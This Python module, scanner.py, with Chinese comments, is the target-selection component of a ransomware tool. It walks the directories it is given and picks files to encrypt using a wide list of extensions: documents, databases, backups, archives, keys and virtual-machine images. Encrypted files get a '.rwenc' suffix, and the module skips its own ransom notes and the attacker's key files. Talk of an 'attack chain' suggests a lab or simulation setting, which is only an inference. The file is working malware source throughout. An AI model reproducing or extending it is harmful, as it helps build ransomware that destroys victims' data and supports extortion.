"""
scanner.py —— 目标文件发现与筛选

只扫描显式传入的目录，不跨盘符、不跟随符号链接跳出根目录。
支持按扩展名白名单、大小上限、排除模式过滤。
"""

from __future__ import annotations

import fnmatch
import os
from dataclasses import dataclass, field
from typing import Iterator, List

# 加密后的文件扩展名
RANSOM_EXTENSION = ".rwenc"

# 默认目标扩展名（覆盖常见文档、图片、数据库、归档、代码、配置等）
DEFAULT_EXTENSIONS = {
    # 文档
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt", ".rtf", ".odt", ".ods",
    ".md", ".csv", ".tsv", ".wps", ".et", ".dps", ".pages", ".numbers", ".key",
    # 图片 / 媒体
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tif", ".tiff", ".svg", ".psd", ".raw",
    ".mp4", ".mov", ".avi", ".mkv", ".mp3", ".wav", ".flac", ".wma",
    # 数据库
    ".db", ".sqlite", ".sqlite3", ".mdb", ".accdb", ".dbf", ".sql", ".backup", ".bak",
    # 归档
    ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2", ".xz", ".iso",
    # 代码 / 配置
    ".py", ".js", ".ts", ".java", ".c", ".cpp", ".h", ".go", ".rs", ".php", ".rb",
    ".sh", ".bat", ".ps1", ".html", ".css", ".json", ".xml", ".yaml", ".yml", ".toml",
    ".ini", ".conf", ".cfg", ".env", ".key", ".pem", ".crt", ".cer",
    # 其他常见
    ".pst", ".ost", ".msg", ".eml", ".vmdk", ".vdi", ".qcow2", ".ova",
}

# 默认排除的文件名模式（避免误伤自己的密钥文件 / 赎金信 / 系统文件）
DEFAULT_EXCLUDE_NAMES = {
    "victim.key", "victim.key.txt", "DECRYPT_INSTRUCTIONS.html",
    "DECRYPT_INSTRUCTIONS.txt", "DECRYPT_INSTRUCTIONS",
    "HOW_TO_DECRYPT.html", "HOW_TO_DECRYPT.txt",
    # 攻击链自生成的密钥材料（含 .pem/.key 扩展名，务必排除，否则会被二次加密）
    "attacker_private.pem", "attacker_public.pem",
}


@dataclass
class ScanOptions:
    extensions: set = field(default_factory=lambda: set(DEFAULT_EXTENSIONS))
    exclude_names: set = field(default_factory=lambda: set(DEFAULT_EXCLUDE_NAMES))
    exclude_patterns: List[str] = field(default_factory=list)   # 额外 glob 排除
    max_size: int = 0            # 0 = 不限制，单位字节
    follow_symlinks: bool = False
    skip_hidden: bool = True     # 跳过点开头的文件/目录


class FileScanner:
    """递归遍历目录，产出待加密文件路径。"""

    def __init__(self, options: ScanOptions | None = None):
        self.options = options or ScanOptions()

    # ---------------------------------------------------------------- 判断

    def is_target(self, path: str) -> bool:
        """判断单个文件是否属于加密目标。"""
        name = os.path.basename(path)
        if self.options.skip_hidden and name.startswith("."):
            return False
        if name in self.options.exclude_names:
            return False
        for pat in self.options.exclude_patterns:
            if fnmatch.fnmatch(name, pat) or fnmatch.fnmatch(path, pat):
                return False
        ext = os.path.splitext(name)[1].lower()
        if self.options.extensions and ext not in self.options.extensions:
            return False
        return True

    # ---------------------------------------------------------------- 遍历

    def walk(self, root: str) -> Iterator[str]:
        """遍历 root 下所有目标文件。root 必须存在。"""
        root = os.path.abspath(root)
        if not os.path.isdir(root):
            raise NotADirectoryError(f"目录不存在: {root}")
        for dirpath, dirnames, filenames in os.walk(root, followlinks=self.options.follow_symlinks):
            # 跳过隐藏目录
            if self.options.skip_hidden:
                dirnames[:] = [d for d in dirnames if not d.startswith(".")]
                filenames = [f for f in filenames if not f.startswith(".")]
            # 跳过已加密文件（.rwenc）所在的递归——只处理原始文件
            for fn in filenames:
                full = os.path.join(dirpath, fn)
                if not self.is_target(full):
                    continue
                if self.options.max_size and os.path.getsize(full) > self.options.max_size:
                    continue
                yield full

    def collect(self, root: str) -> List[str]:
        """一次性收集所有目标文件路径列表。"""
        return list(self.walk(root))
